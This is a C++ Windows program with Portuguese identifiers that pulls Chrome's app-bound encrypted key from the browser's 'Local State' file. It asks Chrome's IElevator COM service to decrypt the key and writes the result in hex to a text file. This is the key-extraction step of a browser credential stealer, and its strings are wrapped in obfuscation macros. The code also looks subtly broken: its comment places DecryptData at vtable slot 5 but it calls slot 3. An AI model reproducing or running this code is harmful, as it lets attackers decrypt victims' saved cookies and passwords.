#include <windows.h>
#include <objbase.h>
#include <cstdio>
#include <string>
#include <vector>

static const CLSID CLSID_Elevator =
    {0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};
static const IID IID_Elevator =
    {0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}};

// vtable do IElevator: QI, AddRef, Release, RunRecoveryCRXElevated, EncryptData, DecryptData
struct IElevatorVtbl {
    void* QueryInterface;
    void* AddRef;
    void* Release;
    void* RunRecoveryCRXElevated;
    void* EncryptData;
    void* DecryptData;
};

typedef HRESULT(STDMETHODCALLTYPE* DecryptDataFn)(void* self, BSTR ciphertext, BSTR* plaintext);

static std::string ler_arquivo(const wchar_t* caminho) {
    HANDLE f = CreateFileW(caminho, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, 0, nullptr);
    if (f == INVALID_HANDLE_VALUE) return {};
    LARGE_INTEGER tam;
    GetFileSizeEx(f, &tam);
    std::string dados(static_cast<size_t>(tam.QuadPart), '\0');
    DWORD lidos = 0;
    ReadFile(f, dados.data(), static_cast<DWORD>(dados.size()), &lidos, nullptr);
    CloseHandle(f);
    dados.resize(lidos);
    return dados;
}

int main() {
    FILE* out = std::fopen("elev_result.txt", "w");
    if (!out) return 1;
    wchar_t base[MAX_PATH] = {};
    GetEnvironmentVariableW(L"LOCALAPPDATA", base, MAX_PATH);
    std::wstring estado = std::wstring(base) + XOBFW(L"\\Google\\Chrome\\User Data\\Local State");
    const std::string json = ler_arquivo(estado.c_str());
    std::fprintf(out, XOBF("Local State: %zu bytes\n"), json.size());

    const std::string agulha = XOBF("\"app_bound_encrypted_key\"");
    size_t pos = json.find(agulha);
    if (pos == std::string::npos) { std::fprintf(out, XOBF("sem app_bound_encrypted_key\n")); std::fclose(out); return 2; }
    pos += agulha.size();
    while (pos < json.size() && json[pos] != '"') ++pos;
    ++pos;
    const size_t fim = json.find('"', pos);
    const std::string b64 = json.substr(pos, fim - pos);
    std::fprintf(out, "base64: %zu chars\n", b64.size());

    DWORD tam = 0;
    CryptStringToBinaryA(b64.c_str(), static_cast<DWORD>(b64.size()), CRYPT_STRING_BASE64,
                         nullptr, &tam, nullptr, nullptr);
    std::vector<unsigned char> bruto(tam);
    CryptStringToBinaryA(b64.c_str(), static_cast<DWORD>(b64.size()), CRYPT_STRING_BASE64,
                         bruto.data(), &tam, nullptr, nullptr);
    std::fprintf(out, "blob: %lu bytes, prefixo=%.4s\n", tam, bruto.data());
    if (tam <= 4) { std::fclose(out); return 3; }
    const std::string payload(reinterpret_cast<const char*>(bruto.data() + 4), tam - 4);

    const HRESULT ini = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    std::fprintf(out, "CoInit=0x%08lx\n", static_cast<unsigned long>(ini));
    void* obj = nullptr;
    const HRESULT hr = CoCreateInstance(CLSID_Elevator, nullptr, CLSCTX_LOCAL_SERVER,
                                        IID_Elevator, &obj);
    std::fprintf(out, "CoCreateInstance=0x%08lx obj=%p\n", static_cast<unsigned long>(hr), obj);
    if (FAILED(hr) || !obj) { std::fclose(out); return 4; }

    IElevatorVtbl* vt = *reinterpret_cast<IElevatorVtbl**>(obj);
    std::fprintf(out, "vtable=%p\n", static_cast<void*>(vt));

    BSTR entrada = SysAllocStringByteLen(payload.data(), static_cast<UINT>(payload.size()));
    BSTR saida = nullptr;
    void** vtabela = *reinterpret_cast<void***>(obj);
    DecryptDataFn decifrar = reinterpret_cast<DecryptDataFn>(vtabela[3]);
    const HRESULT r = decifrar(obj, entrada, &saida);
    std::fprintf(out, "DecryptData=0x%08lx\n", static_cast<unsigned long>(r));
    if (r == S_OK && saida) {
        const UINT n = SysStringByteLen(saida);
        std::fprintf(out, "chave: %u bytes\n", n);
        const unsigned char* p = reinterpret_cast<const unsigned char*>(saida);
        std::string hex;
        const char* hx = "0123456789abcdef";
        for (UINT i = 0; i < n; ++i) { hex += hx[p[i] >> 4]; hex += hx[p[i] & 0x0f]; }
        std::fprintf(out, "hex: %s\n", hex.c_str());
        SysFreeString(saida);
    }
    SysFreeString(entrada);
    reinterpret_cast<IUnknown*>(obj)->Release();
    CoUninitialize();
    std::fclose(out);
    return 0;
}
